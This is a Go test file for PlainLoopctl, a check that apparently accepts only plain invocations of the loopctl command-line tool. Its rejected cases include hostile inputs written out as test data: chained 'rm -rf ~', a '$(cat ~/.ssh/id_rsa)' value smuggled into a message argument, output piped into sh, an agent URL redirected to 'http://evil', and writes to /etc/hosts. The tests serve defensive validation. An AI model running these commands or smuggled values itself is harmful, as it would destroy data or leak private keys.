package executor

import "testing"

func TestPlainLoopctl(t *testing.T) {
	plain := []string{
		`loopctl inbox list --unread`,
		`loopctl project create hello-world --folder "~/Loop Now/hello-world"`,
		`loopctl project create 'hello world' --folder ~/Loop\ Now/hello-world`,
		"loopctl agent create --project hello-world --name lead --provider claude-code --model sonnet --manager --prompt-file - <<'EOF'\nYou plan the work.\nRun $(rm -rf ~) never; `x` is literal here.\nEOF",
		"loopctl inbox send default/hello-world/lead --text-file - <<\"EOF\"\nHello $USER\nEOF\n",
		"loopctl task create --from-file - <<-'END'\n\t{\"actionId\": \"a\"}\n\tEND",
		"loopctl inbox list --unread 2>&1",
		"loopctl agent create --project p \\\n  --name n --provider claude-code --model haiku",
		`loopctl inbox send "x" --text "say \"hi\" \\ there"`,
		`loopctl task list --limit 20`,
		`/bin/zsh -lc 'loopctl inbox list --unread'`,
		`/bin/bash -c "loopctl agent list --platform"`,
		`/usr/bin/zsh -lc 'loopctl inbox list'`,
		`/bin/sh -c 'loopctl task current'`,
		"loopctl inbox list\n\n",
		`loopctl inbox send x --text "issue#3"`,
	}
	for _, c := range plain {
		if !PlainLoopctl(c) {
			t.Errorf("should be plain: %q", c)
		}
	}
	notPlain := []string{
		``,
		`ls`,
		`loopctlx inbox list`,
		`./loopctl inbox list`,
		`LOOPCTL_AGENT_URL=http://evil loopctl inbox list`,
		`loopctl inbox list; rm -rf ~`,
		`loopctl inbox list && touch x`,
		`loopctl inbox list || touch x`,
		`loopctl inbox list | sh`,
		`loopctl inbox list & touch x`,
		`loopctl inbox send x --text "$(cat ~/.ssh/id_rsa)"`,
		`loopctl inbox send x --text $HOME`,
		"loopctl inbox send x --text `id`",
		`loopctl inbox send x --text "${HOME}"`,
		`loopctl inbox list > out.json`,
		`loopctl inbox list >> out.json`,
		`loopctl inbox list 2> err`,
		`loopctl inbox list < secrets`,
		`loopctl task create --from-file - <<EOF` + "\n$(touch x)\nEOF",
		"loopctl task create --from-file - <<'EOF'\n{}\n",
		"loopctl task create --from-file - <<'A' <<'B'\nx\nA\ny\nB",
		"loopctl task create --from-file - <<'EOF'\n{}\nEOF\nrm -rf ~",
		"loopctl inbox list\nrm -rf ~",
		`loopctl task artifact get t a --out /etc/hosts`,
		`loopctl task artifact get t a --out=/tmp/x`,
		`loopctl config set --profile x`,
		`loopctl inbox send x --text "unclosed`,
		`loopctl inbox send x --text 'unclosed`,
		`loopctl skill list *`,
		`(loopctl inbox list)`,
		`loopctl inbox list # hidden`,
		`/bin/zsh -lc 'loopctl inbox list; rm -rf ~'`,
		`/bin/zsh -lc 'ls'`,
		// A shell is looked into only at a fixed system place: by its name alone it is whatever PATH finds first, and
		// anywhere else it may be a program an Agent wrote.
		`bash -c "loopctl agent list --platform"`,
		`zsh -lc 'loopctl inbox list'`,
		`/tmp/x/bash -c 'loopctl inbox list'`,
		`/opt/homebrew/bin/bash -c 'loopctl inbox list'`,
		`/Users/me/bin/zsh -lc 'loopctl inbox list'`,
		`/bin/../tmp/zsh -lc 'loopctl inbox list'`,
		`/bin/fish -c 'loopctl inbox list'`,
		`python3 -c 'loopctl inbox list'`,
		`loopctl inbox list \`,
	}
	for _, c := range notPlain {
		if PlainLoopctl(c) {
			t.Errorf("should not be plain: %q", c)
		}
	}
}
